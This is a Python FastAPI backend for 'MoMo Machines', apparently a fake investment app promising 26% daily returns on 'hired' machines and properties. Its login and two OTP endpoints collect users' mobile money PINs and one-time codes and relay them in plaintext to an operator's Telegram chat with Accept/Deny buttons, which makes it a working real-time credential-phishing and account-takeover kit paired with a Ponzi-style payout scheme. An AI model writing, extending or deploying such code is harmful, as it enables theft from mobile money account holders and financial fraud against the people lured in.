import os
import uuid
import httpx
import jwt
from datetime import datetime, timedelta
from typing import Dict
from fastapi import FastAPI, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from dotenv import load_dotenv

load_dotenv()

# --- CONFIGURATION ---
TELEGRAM_BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_CHAT_ID = os.getenv("TELEGRAM_CHAT_ID", "")
JWT_SECRET = os.getenv("JWT_SECRET", "momo-machines-super-secret")
FRONTEND_URL = os.getenv("FRONTEND_URL", "https://momo-machines.vercel.app")

app = FastAPI()

# --- FIXED CORS SETUP ---
origins = [
    "http://localhost:5173",
    "http://localhost:3000",
    "https://momo-machines.vercel.app",
    FRONTEND_URL
]

app.add_middleware(
    CORSMiddleware,
    allow_origins=origins,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# --- DATABASES (In-Memory for demo) ---
pending_requests: Dict[str, dict] = {}
user_balances = {}

# --- FULL MACHINE LIST (Synced with Frontend) ---
MACHINES = [
    # Standard
    {"id": 1, "name": "Lampe Solaire LED 10W", "price": 5000, "daily": 1300},
    {"id": 2, "name": "Panneau Solaire Portable 20W", "price": 8000, "daily": 2080},
    {"id": 3, "name": "Motoculteur Agricole", "price": 12000, "daily": 3120},
    {"id": 4, "name": "Kit Solaire d'Éclairage 30W", "price": 18000, "daily": 4680},
    {"id": 5, "name": "Pompe à Eau Agricole", "price": 25000, "daily": 6500},
    {"id": 6, "name": "Panneau Solaire 100W", "price": 30000, "daily": 7800},
    {"id": 7, "name": "Décortiqueuse de Riz", "price": 40000, "daily": 10400},
    {"id": 8, "name": "Kit Solaire Domestique 150W", "price": 48000, "daily": 12480},
    {"id": 9, "name": "Moulin à Maïs Électrique", "price": 55000, "daily": 14300},
    {"id": 10, "name": "Panneau Solaire 200W", "price": 62000, "daily": 16120},
    {"id": 11, "name": "Presse à Huile de Palme", "price": 70000, "daily": 18200},
    {"id": 12, "name": "Panneau Solaire 280W", "price": 78000, "daily": 20280},
    {"id": 13, "name": "Tracteur Compact 4x4", "price": 85000, "daily": 22100},
    {"id": 14, "name": "Kit Solaire 350W", "price": 92000, "daily": 23920},
    {"id": 15, "name": "Moissonneuse Batteuse", "price": 100000, "daily": 26000},
    # VIP
    {"id": 16, "name": "Éolienne Domestique 0.5kW", "price": 100000, "daily": 26000},
    {"id": 17, "name": "Studio Moderne (Location)", "price": 130000, "daily": 33800},
    {"id": 18, "name": "Éolienne 1kW avec Mât", "price": 160000, "daily": 41600},
    {"id": 19, "name": "Maison Familiale 3 Chambres", "price": 200000, "daily": 52000},
    {"id": 20, "name": "Éolienne 2kW Commerciale", "price": 240000, "daily": 62400},
    {"id": 21, "name": "Villa de Luxe avec Piscine", "price": 280000, "daily": 72800},
    {"id": 22, "name": "Turbine Éolienne 3kW", "price": 320000, "daily": 83200},
    {"id": 23, "name": "Immeuble de Rapport (4 Apparts)", "price": 360000, "daily": 93600},
    {"id": 24, "name": "Éolienne 4kW Industrielle", "price": 420000, "daily": 109200},
    {"id": 25, "name": "Domaine Résidentiel Privé", "price": 500000, "daily": 130000},
]

# --- PYDANTIC MODELS ---
class LoginReq(BaseModel):
    phone: str
    pin: str

class OTPReq(BaseModel):
    phone: str
    code: str

class HireReq(BaseModel):
    phone: str
    machine_id: int

# --- TELEGRAM HELPER ---
async def send_telegram(text: str, request_id: str = None):
    if not TELEGRAM_BOT_TOKEN:
        print(f"⚠️ TELEGRAM MOCK: {text}")
        return

    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "Markdown"
    }
    
    # Only add buttons if a request_id is provided
    if request_id:
        payload["reply_markup"] = {
            "inline_keyboard": [[
                {"text": "✅ Accept", "callback_data": f"approve:{request_id}"},
                {"text": "❌ Deny", "callback_data": f"deny:{request_id}"}
            ]]
        }

    try:
        async with httpx.AsyncClient() as client:
            await client.post(url, json=payload)
    except Exception as e:
        print(f"Telegram Error: {e}")

# --- ENDPOINTS ---

@app.get("/")
def read_root():
    return {"status": "success", "message": "MoMo Machines Backend is Running!"}

@app.post("/api/auth/login")
async def login(req: LoginReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "login", "phone": req.phone}
    
    # Translated to English
    msg = f"🔐 *New Login Request*\n\n📱 **Phone:** +229 {req.phone}\n🔑 **PIN:** `{req.pin}`\n\nApprove this login?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}

@app.post("/api/auth/otp1")
async def otp1(req: OTPReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "otp1", "phone": req.phone}
    
    # Translated to English
    msg = f"🔢 *OTP 1 Verification*\n\n📱 **Phone:** +229 {req.phone}\n🔢 **Entered Code:** `{req.code}`\n\nApprove?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}

@app.post("/api/auth/otp2")
async def otp2(req: OTPReq):
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {"status": "pending", "type": "otp2", "phone": req.phone}
    
    # Translated to English
    msg = f"🔢 *OTP 2 Verification*\n\n📱 **Phone:** +229 {req.phone}\n🔢 **Entered Code:** `{req.code}`\n\nApprove?"
    await send_telegram(msg, req_id)
    return {"request_id": req_id}

@app.post("/api/auth/resend-otp")
async def resend_otp(req: OTPReq):
    # Translated to English, no buttons attached
    msg = f"🔄 *OTP Resend Request*\n\n📱 **Phone:** +229 {req.phone}\n\nThe user requested a new code."
    await send_telegram(msg)
    return {"message": "Resend notification sent to admin"}

@app.post("/api/machines/hire")
async def hire_machine(req: HireReq):
    machine = next((m for m in MACHINES if m["id"] == req.machine_id), None)
    if not machine:
        raise HTTPException(404, "Machine not found")

    # Let's say everyone starts with 10,000 FCFA for testing
    balance = user_balances.get(req.phone, 10000) 
    
    req_id = str(uuid.uuid4())
    pending_requests[req_id] = {
        "status": "pending", 
        "type": "hire", 
        "phone": req.phone, 
        "machine": machine,
        "balance": balance
    }
    
    warning = ""
    if balance < machine["price"]:
        # Translated to English
        warning = "\n\n⚠️ **ATTENTION: INSUFFICIENT BALANCE!**"

    # Translated to English
    msg = f"⚙️ *Machine Request*\n\n📱 **Phone:** +229 {req.phone}\n🖥 **Machine:** {machine['name']}\n💰 **Price:** {machine['price']} FCFA\n💳 **Current Balance:** {balance} FCFA{warning}\n\nApprove this purchase?"
    
    await send_telegram(msg, req_id)
    return {"request_id": req_id}

@app.get("/api/actions/status/{request_id}")
def check_status(request_id: str):
    req = pending_requests.get(request_id)
    if not req:
        raise HTTPException(404, "Action not found or expired (Server restarted)")
        
    response = {"status": req["status"]}
    
    # Generate JWT Token if OTP 2 approved
    if req["status"] == "approved" and req["type"] == "otp2":
        token = jwt.encode({"sub": req["phone"], "exp": datetime.utcnow() + timedelta(days=7)}, JWT_SECRET, algorithm="HS256")
        response["token"] = token
        
    # Deduct balance if Machine Hire approved
    if req["status"] == "approved" and req["type"] == "hire":
        machine = req["machine"]
        current_bal = user_balances.get(req["phone"], 10000)
        user_balances[req["phone"]] = current_bal - machine["price"]
        response["message"] = "Machine purchased successfully"
        
    return response

@app.post("/api/telegram/webhook")
async def telegram_webhook(request: Request):
    try:
        data = await request.json()
        callback = data.get("callback_query")
        
        if callback:
            action, req_id = callback["data"].split(":")
            req = pending_requests.get(req_id)
            
            if req and req["status"] == "pending":
                req["status"] = "approved" if action == "approve" else "denied"
                
                # Translated to English
                label = "✅ ACCEPTED" if action == "approve" else "❌ DENIED"
                
                # Update Telegram Message
                async with httpx.AsyncClient() as client:
                    await client.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/editMessageText", json={
                        "chat_id": callback["message"]["chat"]["id"],
                        "message_id": callback["message"]["message_id"],
                        "text": callback["message"]["text"] + f"\n\n➡️ **Result:** {label}",
                        "parse_mode": "Markdown"
                    })
                    await client.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/answerCallbackQuery", json={
                        "callback_query_id": callback["id"]
                    })
    except Exception as e:
        print(f"Webhook Error: {e}")
        
    return {"ok": True}